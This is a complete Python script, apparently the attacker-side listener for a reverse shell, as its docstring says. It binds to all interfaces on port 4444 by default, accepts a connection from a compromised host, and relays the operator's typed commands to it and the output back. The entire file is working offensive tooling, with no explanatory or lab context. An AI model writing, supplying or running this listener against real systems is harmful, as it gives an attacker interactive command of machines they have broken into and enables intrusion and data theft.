#!/usr/bin/env python3
"""Single-client interactive listener for the reverse shell."""
import socket
import sys
import threading


def relay(conn: socket.socket) -> None:
    def socket_to_stdout() -> None:
        try:
            while True:
                data = conn.recv(4096)
                if not data:
                    break
                sys.stdout.buffer.write(data)
                sys.stdout.buffer.flush()
        except OSError:
            pass
        print("\n[client disconnected]", flush=True)

    def stdin_to_socket() -> None:
        try:
            while True:
                line = sys.stdin.buffer.readline()
                if not line:
                    break
                conn.sendall(line)
        except OSError:
            pass

    up = threading.Thread(target=socket_to_stdout, daemon=True)
    down = threading.Thread(target=stdin_to_socket, daemon=True)
    up.start()
    down.start()
    up.join(timeout=None)


def main(argv: list[str]) -> int:
    try:
        port = int(argv[1]) if len(argv) > 1 else 4444
    except ValueError:
        print("port must be an integer", file=sys.stderr)
        return 2
    if not 0 < port < 65536:
        print("port out of range", file=sys.stderr)
        return 2

    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", port))
    srv.listen(1)
    print(f"listening on 0.0.0.0:{port}", flush=True)

    while True:
        conn, addr = srv.accept()
        print(f"[+] connection from {addr[0]}:{addr[1]}", flush=True)
        relay(conn)
        conn.close()


if __name__ == "__main__":
    raise SystemExit(main(sys.argv))
